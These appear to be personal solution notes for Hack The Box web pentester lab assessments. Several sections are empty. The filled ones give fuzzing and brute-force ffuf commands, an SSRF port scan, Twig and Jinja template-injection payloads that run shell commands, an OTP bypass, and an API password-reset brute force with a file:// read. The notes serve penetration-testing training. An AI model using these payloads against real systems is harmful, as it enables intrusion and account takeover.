
## HTB Web Pentester Skills Assessments  

- [Web proxies](#web-proxies) 
- [Info gathering](#info-gathering) 
- [Fuzzing](#fuzzing) 
- [XSS](#xss) 
- [SQLi](#sqli) 
- [Command injection](#command-injection) 
- [File uploads](#file-uploads) 
- [Server-side attacks](#server-side-attacks) 
- [Brute forcing](#brute-forcing) 
- [Authentication](#authentication) 
- [Web attacks](#web-attacks) 
- [File inclusion](#file-inclusion) 
- [API attacks](#api-attacks) 
- [Common applications](#common-applications) 

---- 

### Web proxies 



---- 

### Info gathering 



---- 

### Fuzzing 

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://{{IP}}/FUZZ -e .php,.html,.txt,.bak,.js -v -recursion 
ffuf -u http://{{IP}}/admin/panel.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "accessID=FUZZ" -w /usr/share/seclists/Discovery/Web-Content/common.txt -v -fs 58 
ffuf -u http://{{IP}}/admin/panel.php?accessID=FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200 -v -fs 58 
echo "{{IP}} fuzzing_fun.htb" | sudo tee -a /etc/hosts
echo "{{IP}} hidden.fuzzing_fun.htb" | sudo tee -a /etc/hosts
ffuf -u http://fuzzing_fun.htb:39091 -H "Host: FUZZ.fuzzing_fun.htb:39091" -w /usr/share/seclists/Discovery/Web-Content/common.txt -fc 403,404
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://hidden.fuzzing_fun.htb:39091/godeep/FUZZ -e .php,.html,.txt,.bak,.js -v -recursion
```

---- 

### XSS 



---- 

### SQLi 



---- 

### Command injection 



---- 

### File uploads 



---- 

### Server side attacks 

```bash 
ffuf -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt -u {{IP}} -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "api=http://127.0.0.1/FUZZ.php" -fr "Server at 127.0.0.1 Port 80" # Check pages 
ffuf -w ./numbers.txt -u {{IP}}/ -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "api=http://127.0.0.1:FUZZ" -fr "Couldn't connect to server" # Check ports 
```

In burp | browser = `api=http://truckapi.htb/?id%3D{{['cat${IFS}/flag.txt']|filter('system')}}` for Twig 

Or `{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}` for Jinja 

---- 

### Brute forcing 



---- 

### Authentication 

```bash
grep '[[:upper:]]' rockyou.txt | grep '[[:lower:]]' | grep '[[:digit:]]' | grep -E '.{12}' > sa.txt
ffuf -w /opt/useful/seclists/Usernames/xato-net-10-million-usernames.txt -u http://{{IP}}/login.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "username=FUZZ&password=invalid" -fr "Unknown username or password."
ffuf -w ./sa.txt -u http://{{IP}}/login.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "username={{USERNAME}}&password=FUZZ" -fr "Invalid credentials."
# OTP fuzzing is a red herring. 
```

At OTP page force open /profile.php then use Burp to change *302 Found* => **200 OK**. 

---- 

### Web attacks 



---- 

### File inclusion 



---- 

### API attacks 

First log in and call `GET /api/v2/suppliers` to get list of emails. 
Observe that `{{API}}/security-question-answers` only asks for email & colour. 

```bash
ffuf -u 'http://{{IP}}/{{API}}/security-question-answers' -X 'POST' -H 'accept: application/json' -H 'Content-Type: application/json' -d '{
  "SupplierEmail": "EMAIL",
  "SecurityQuestionAnswer": "COLOUR",
  "NewPassword": "P@ssword1234"
}' -w colors.txt:COLOUR -w emails.txt:EMAIL -ic -fr 'false'
# This also updates the password. 
```

Next log in as found user and observe that `PATCH /api/v2/suppliers/current-user/cv` allows "file:///flag.txt" in URI field. 

Finally call `GET /api/v2/suppliers/current-user/cv` to get the flag in base64. 

---- 

### Common applications 



---- 
